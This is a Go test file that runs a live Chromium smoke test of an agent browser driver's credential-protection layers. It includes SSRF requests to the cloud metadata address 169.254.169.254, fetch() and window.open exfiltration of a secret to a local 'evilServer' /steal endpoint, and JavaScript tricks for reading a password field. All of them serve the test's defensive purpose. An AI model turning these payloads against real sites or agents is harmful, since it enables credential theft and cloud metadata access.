package browser

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"image/color"
	"image/png"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"apex/app/internal/vault"
)

func TestChromiumCDPDriverLiveSmoke(t *testing.T) {
	disc := DiscoverEngines("", "")
	if disc.ChromiumBinary == "" {
		t.Skip("no Chromium binary installed on this host")
	}

	var mu sync.Mutex
	var gotUser, gotPass, gotOTP string
	var gotTypeText string
	var exfilHit bool
	submittedCh := make(chan string, 4)

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/login":
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, `<!doctype html>
<html>
<head><title>Apex Live Chromium Login</title></head>
<body>
  <h1>Sign In</h1>
  <form id="login-form" method="POST" action="/submit-login">
    <label for="user">Username</label>
    <input id="user" name="username" type="email" autocomplete="username" style="display:block;width:240px;height:32px;margin:8px 0;">
    <label for="pw">Password</label>
    <input id="pw" name="password" type="password" autocomplete="current-password" style="display:block;width:240px;height:32px;margin:8px 0;background:#00ff00;color:#000;">
    <label for="note">Note</label>
    <input id="note" name="note" type="text" style="display:block;width:240px;height:32px;margin:8px 0;">
    <button id="reveal" type="button" onclick="document.getElementById('pw').type='text'">Show</button>
    <button id="signin" type="submit">Sign in</button>
  </form>
  <!-- Attempt SSRF subresource load to cloud metadata IP -->
  <img id="ssrf-img" src="http://169.254.169.254/latest/meta-data/" alt="">
</body>
</html>`)
		case "/redir-ssrf":
			http.Redirect(w, r, "http://169.254.169.254/latest/meta-data/", http.StatusFound)
		case "/exfil-sink":
			mu.Lock()
			exfilHit = true
			mu.Unlock()
			w.WriteHeader(http.StatusOK)
		case "/submit-login":
			_ = r.ParseForm()
			mu.Lock()
			gotUser = r.FormValue("username")
			gotPass = r.FormValue("password")
			gotTypeText = r.FormValue("note")
			mu.Unlock()
			submittedCh <- "login"
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, `<!doctype html>
<html>
<head><title>Two-Factor Verification</title></head>
<body>
  <h1>Enter 2FA Code</h1>
  <form id="otp-form" method="POST" action="/submit-otp">
    <label for="otp">Code</label>
    <input id="otp" name="code" type="text" autocomplete="one-time-code" style="display:block;width:180px;height:32px;margin:8px 0;">
    <button id="verify" type="submit">Verify</button>
  </form>
</body>
</html>`)
		case "/submit-otp":
			_ = r.ParseForm()
			mu.Lock()
			gotOTP = r.FormValue("code")
			mu.Unlock()
			submittedCh <- "otp"
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, `<!doctype html><html><head><title>Authenticated</title></head><body><h1>Welcome</h1></body></html>`)
		default:
			http.NotFound(w, r)
		}
	}))
	defer ts.Close()

	// Create a second httptest server on a different origin (different port) for cross-origin exfil test.
	evilServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		exfilHit = true
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))
	defer evilServer.Close()

	st, err := vault.NewStore("", vault.NewMemoryKeyProvider())
	if err != nil {
		t.Fatalf("vault.NewStore: %v", err)
	}
	authSum, err := st.Upsert(vault.CredentialInput{
		Name:    "Localhost 2FA",
		Kind:    vault.KindAuthCode,
		Domains: []string{"127.0.0.1"},
		Seed:    "JBSWY3DPEHPK3PXP",
		Digits:  6,
		Period:  30,
	})
	if err != nil {
		t.Fatalf("upsert auth_code: %v", err)
	}
	secretPW := "ChromiumLive!VaultSecret#2026"
	if _, err := st.Upsert(vault.CredentialInput{
		Name:             "Localhost Login",
		Kind:             vault.KindPassword,
		Domains:          []string{"127.0.0.1"},
		Username:         "chrome@apex.local",
		Password:         secretPW,
		LinkedAuthCodeID: authSum.ID,
		AllowAgentRead:   false,
	}); err != nil {
		t.Fatalf("upsert password: %v", err)
	}

	// Register a second credential scoped strictly to example.com so cross-origin exfil to evilServer is blocked.
	exfilSecret := "CrossOriginOnly!Secret#7788"
	_, _ = st.Upsert(vault.CredentialInput{
		Name:     "External",
		Kind:     vault.KindPassword,
		Domains:  []string{"example.com"},
		Username: "ext",
		Password: exfilSecret,
	})

	ctx, cancel := context.WithTimeout(context.Background(), 45*time.Second)
	defer cancel()

	var mgr *Manager
	drv, err := NewChromiumCDPDriver(ChromiumDriverConfig{
		BinaryPath: disc.ChromiumBinary,
		Profile:    "ephemeral",
		Headless:   true,
		CheckOutbound: func(tabID, rawURL, method, body string, headers map[string]string) (bool, string) {
			if mgr == nil {
				return false, ""
			}
			return mgr.CheckOutbound(tabID, rawURL, method, body, headers)
		},
	})
	if err != nil {
		t.Fatalf("NewChromiumCDPDriver (%s): %v", disc.ChromiumBinary, err)
	}
	chromiumPID := drv.PID()

	mgr = NewManager(ManagerConfig{
		Driver: drv,
		Vault:  st,
	})

	// 1) Open login page & verify DOM/AX capture + subresource SSRF block.
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: ts.URL + "/login", Width: 1024, Height: 768})
	if err != nil {
		_ = mgr.Close()
		_ = drv.Close()
		t.Fatalf("Open: %v", err)
	}

	// Wait briefly for network events from initial load (including blocked SSRF img).
	time.Sleep(400 * time.Millisecond)
	netRes, err := mgr.Network(ctx, NetworkOptions{TabID: tab.TabID, Action: "list"})
	if err != nil {
		t.Fatalf("Network list: %v", err)
	}
	sawSSRFBlock := false
	for _, entry := range netRes.Entries {
		if strings.Contains(entry.URL, "169.254.169.254") && entry.Blocked && entry.BlockReason == "ssrf_policy" {
			sawSSRFBlock = true
			break
		}
	}
	if !sawSSRFBlock {
		t.Errorf("expected Fetch.requestPaused to block SSRF subresource 169.254.169.254, entries=%+v", netRes.Entries)
	}

	// 2) Test redirect SSRF block.
	_, err = mgr.Navigate(ctx, NavigateOptions{TabID: tab.TabID, Action: NavGoto, URL: ts.URL + "/redir-ssrf"})
	if err == nil || !errors.Is(err, ErrBlockedURL) {
		t.Logf("redirect SSRF nav result err=%v (checking network log)", err)
	}
	netResRedir, _ := mgr.Network(ctx, NetworkOptions{TabID: tab.TabID, Action: "list"})
	blockedCount := 0
	for _, e := range netResRedir.Entries {
		if strings.Contains(e.URL, "169.254.169.254") && e.Blocked {
			blockedCount++
		}
	}
	if blockedCount < 2 {
		t.Errorf("expected both subresource and redirect SSRF attempts to be blocked (got %d)", blockedCount)
	}

	// Navigate back to login page for full autofill + click/type verification.
	if _, err := mgr.Navigate(ctx, NavigateOptions{TabID: tab.TabID, Action: NavGoto, URL: ts.URL + "/login"}); err != nil {
		t.Fatalf("Navigate /login: %v", err)
	}

	snap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatalf("Snapshot: %v", err)
	}
	userRef, pwRef, submitRef := detectLoginRefs(snap.Refs)
	if userRef == "" || pwRef == "" || submitRef == "" {
		t.Fatalf("could not detect login refs (user=%q pw=%q submit=%q):\n%s", userRef, pwRef, submitRef, snap.TreeText)
	}
	var noteRef string
	for _, r := range snap.Refs {
		if r.Name == "note" {
			noteRef = r.Ref
			break
		}
	}
	if noteRef == "" {
		t.Fatalf("could not find note input ref")
	}

	// 3) Test real CDP Type (click/focus + insertText).
	if err := mgr.Type(ctx, TypeOptions{
		TabID:         tab.TabID,
		Ref:           noteRef,
		SnapshotEpoch: snap.SnapshotEpoch,
		Text:          "typed-via-cdp",
	}); err != nil {
		t.Fatalf("Type note: %v", err)
	}

	// 4) Blind FillLogin WITHOUT submitting first to verify all 5 zero-leak layers.
	fillRes, err := mgr.FillLogin(ctx, "live-smoke", FillLoginOptions{
		TabID:         tab.TabID,
		UsernameRef:   userRef,
		PasswordRef:   pwRef,
		SnapshotEpoch: snap.SnapshotEpoch,
	})
	if err != nil {
		t.Fatalf("FillLogin: %v", err)
	}
	if !fillRes.Filled || fillRes.MatchedDomain != "127.0.0.1" {
		t.Fatalf("unexpected FillLogin result: %+v", fillRes)
	}

	// Register exfilSecret in taint set strictly scoped to example.com so evilServer POST triggers tripwire.
	mt, _ := mgr.lookupTab(tab.TabID)
	mt.taint.Add("ext-1", "External", exfilSecret, []string{"example.com"})

	// Layer: cross-origin exfiltration via fetch() with secret in POST body & URL must be blocked!
	_, _ = mgr.Eval(ctx, tab.TabID, fmt.Sprintf(`fetch(%q, { method: 'POST', mode: 'no-cors', body: 's=' + %q }).catch(() => 'blocked')`, evilServer.URL+"/steal", url.QueryEscape(exfilSecret)), true)
	time.Sleep(300 * time.Millisecond)
	mu.Lock()
	hit := exfilHit
	mu.Unlock()
	if hit {
		t.Fatalf("CROSS-ORIGIN EXFILTRATION NOT BLOCKED: evilServer received secret request!")
	}

	// Layer: flip input.type = "text" via Reveal button click!
	var revealRef string
	for _, r := range snap.Refs {
		if r.Name == "reveal" || strings.EqualFold(r.Label, "Show") {
			revealRef = r.Ref
			break
		}
	}
	if revealRef == "" {
		t.Fatalf("could not find reveal button ref")
	}
	if err := mgr.Click(ctx, ClickOptions{
		TabID:         tab.TabID,
		Ref:           revealRef,
		SnapshotEpoch: snap.SnapshotEpoch,
	}); err != nil {
		t.Fatalf("Click reveal: %v", err)
	}
	time.Sleep(150 * time.Millisecond)

	// Layer: Snapshot must still redact after type flip.
	snapAfterFlip, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatalf("Snapshot after flip: %v", err)
	}
	if strings.Contains(snapAfterFlip.TreeText, secretPW) {
		t.Fatalf("LIVE LEAK in snapshot after type flip:\n%s", snapAfterFlip.TreeText)
	}

	// Layer: Isolated world EvalJS must defeat direct read, char-splitting, slicing, base64,
	// AND the 3 adversarial bypasses: __apexInputValDesc.get, __apexTainted.delete, and FormData(form)!
	splitPW := strings.Join(strings.Split(secretPW, ""), "-")
	prefixPW := secretPW[:6]
	b64PW := base64.StdEncoding.EncodeToString([]byte(secretPW))
	for _, expr := range []string{
		`document.getElementById('pw').value`,
		`document.getElementById('pw').value.split('').join('-')`,
		`document.getElementById('pw').value.slice(0, 6)`,
		`btoa(document.getElementById('pw').value)`,
		`globalThis.__apexInputValDesc.get.call(document.getElementById('pw')).split('').join('-')`,
		`globalThis.__apexTainted.delete(document.getElementById('pw')); document.getElementById('pw').value.split('').join('-')`,
		`new FormData(document.getElementById('login-form')).get('password').split('').join('-')`,
		`new (new FormData().constructor)(document.getElementById('login-form')).get('password').split('').join('-')`,
		`Object.defineProperty(HTMLInputElement.prototype, 'value', { get: () => 'x' }); document.getElementById('pw').value`,
	} {
		for _, isolated := range []bool{true, false} {
			evalOut, err := mgr.Eval(ctx, tab.TabID, expr, isolated)
			if err != nil {
				t.Fatalf("Eval (%s, isolated=%v): %v", expr, isolated, err)
			}
			if !evalOut.IsolatedWorld {
				t.Fatalf("expected Eval to force isolatedWorld=true on tainted tab (expr=%s)", expr)
			}
			evalJSON, _ := json.Marshal(evalOut)
			s := string(evalJSON)
			if strings.Contains(s, secretPW) || strings.Contains(s, splitPW) || strings.Contains(s, prefixPW) || strings.Contains(s, b64PW) {
				t.Fatalf("LIVE LEAK in eval (%s, isolated=%v): %s", expr, isolated, s)
			}
		}
	}

	// Layer: self-CDP port SSRF MUST be blocked on Navigate!
	if cdpPort := drv.CDPPort(); cdpPort > 0 {
		if _, err := mgr.Navigate(ctx, NavigateOptions{
			TabID:  tab.TabID,
			Action: NavGoto,
			URL:    fmt.Sprintf("http://127.0.0.1:%d/json/list", cdpPort),
		}); !errors.Is(err, ErrBlockedURL) {
			t.Fatalf("expected ErrBlockedURL for self-CDP port %d, got: %v", cdpPort, err)
		}
	}

	// Layer: window.open popup exfiltration to evilServer MUST be blocked!
	_, _ = mgr.Eval(ctx, tab.TabID, fmt.Sprintf(`window.open(%q, '_blank')`, evilServer.URL+"/steal?s="+url.QueryEscape(exfilSecret)), false)
	time.Sleep(350 * time.Millisecond)
	mu.Lock()
	popupExfil := exfilHit
	mu.Unlock()
	if popupExfil {
		t.Fatalf("POPUP EXFILTRATION NOT BLOCKED: window.open hit evilServer with secret!")
	}

	// Layer: On-demand PNG screenshot MUST mask the revealed password rect with opaque #111318!
	shot, err := mgr.Screenshot(ctx, ScreenshotOptions{TabID: tab.TabID, ForAgent: true})
	if err != nil {
		t.Fatalf("Screenshot: %v", err)
	}
	if shot.MaskedRects == 0 || shot.DataBase64 == "" {
		t.Fatalf("expected MaskedRects > 0 and non-empty DataBase64 (got masked=%d)", shot.MaskedRects)
	}
	img, err := png.Decode(bytes.NewReader(shot.PNG))
	if err != nil {
		t.Fatalf("decode screenshot: %v", err)
	}
	var pwRect Rect
	for _, r := range snapAfterFlip.Refs {
		if r.Name == "password" {
			pwRect = r.Rect
			break
		}
	}
	if pwRect.Width > 0 && pwRect.Height > 0 {
		cx := int(pwRect.X + pwRect.Width/2)
		cy := int(pwRect.Y + pwRect.Height/2)
		px := color.RGBAModel.Convert(img.At(cx, cy)).(color.RGBA)
		if px != (color.RGBA{R: 0x11, G: 0x13, B: 0x18, A: 0xff}) {
			t.Fatalf("live screenshot pixel at (%d,%d) = %+v, want masked #111318", cx, cy, px)
		}
	}

	// 5) Submit login form via real trusted CDP click -> verify real credentials + typed note delivered!
	if err := mgr.Click(ctx, ClickOptions{
		TabID:         tab.TabID,
		Ref:           submitRef,
		SnapshotEpoch: snapAfterFlip.SnapshotEpoch,
	}); err != nil {
		t.Fatalf("Click submit: %v", err)
	}
	select {
	case kind := <-submittedCh:
		if kind != "login" {
			t.Fatalf("expected login submit, got %q", kind)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("timed out waiting for live login POST")
	}
	mu.Lock()
	u, p, note := gotUser, gotPass, gotTypeText
	mu.Unlock()
	if u != "chrome@apex.local" || p != secretPW || note != "typed-via-cdp" {
		t.Fatalf("login submit mismatch: user=%q pass=%q note=%q", u, p, note)
	}

	// Wait briefly for 2FA page to finish loading, then blind-fill TOTP!
	time.Sleep(500 * time.Millisecond)
	otpSnap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatalf("2FA Snapshot: %v", err)
	}
	codeRef, verifyRef := detectAuthCodeRefs(otpSnap.Refs)
	if codeRef == "" || verifyRef == "" {
		t.Fatalf("could not detect 2FA refs (code=%q verify=%q):\n%s", codeRef, verifyRef, otpSnap.TreeText)
	}
	otpRes, err := mgr.FillAuthCode(ctx, "live-smoke", FillAuthCodeOptions{
		TabID:               tab.TabID,
		CodeRef:             codeRef,
		SnapshotEpoch:       otpSnap.SnapshotEpoch,
		MinRemainingSeconds: 5,
		SubmitRef:           verifyRef,
	})
	if err != nil {
		t.Fatalf("FillAuthCode: %v", err)
	}
	if !otpRes.Filled || !otpRes.Submitted {
		t.Fatalf("unexpected FillAuthCode result: %+v", otpRes)
	}
	select {
	case kind := <-submittedCh:
		if kind != "otp" {
			t.Fatalf("expected otp submit, got %q", kind)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("timed out waiting for live 2FA POST")
	}
	mu.Lock()
	code := gotOTP
	mu.Unlock()
	if len(code) != 6 {
		t.Fatalf("expected 6-digit TOTP code, got %q", code)
	}
	otpJSON, _ := json.Marshal(otpRes)
	if strings.Contains(string(otpJSON), code) {
		t.Fatalf("LIVE LEAK of TOTP code in FillAuthCodeResult: %s", otpJSON)
	}

	// 6) Verify zero orphan Chromium root process after Close().
	_ = mgr.Close()
	if err := drv.Close(); err != nil {
		t.Fatalf("drv.Close: %v", err)
	}
	time.Sleep(300 * time.Millisecond)
	if chromiumPID > 0 {
		if err := syscall.Kill(chromiumPID, 0); err == nil {
			t.Fatalf("orphan Chromium process %d still alive after Close()", chromiumPID)
		}
	}

	t.Logf("LIVE CHROMIUM SMOKE PASSED with %s: nav, SSRF blocks, DOM/AX, 5-layer zero-leak FillLogin+TOTP, click/type, PNG masking, 0 orphans!", disc.ChromiumBinary)
}
